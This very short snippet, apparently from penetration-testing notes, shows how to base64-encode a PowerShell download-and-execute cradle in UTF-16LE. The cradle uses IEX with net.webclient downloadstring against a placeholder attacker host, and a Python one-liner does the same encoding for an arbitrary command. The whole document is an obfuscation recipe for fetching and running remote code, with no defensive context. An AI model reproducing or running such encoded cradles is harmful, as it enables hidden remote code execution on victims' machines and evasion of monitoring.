`echo -n "IEX ((new-object net.webclient).downloadstring('http://xx.xx.xx.xx:xx/xxx'))" | iconv -t UTF-16LE | base64 -w 0`

```
from base64 import b64encode
b64encode('echo blah'.encode('UTF-16LE'))
```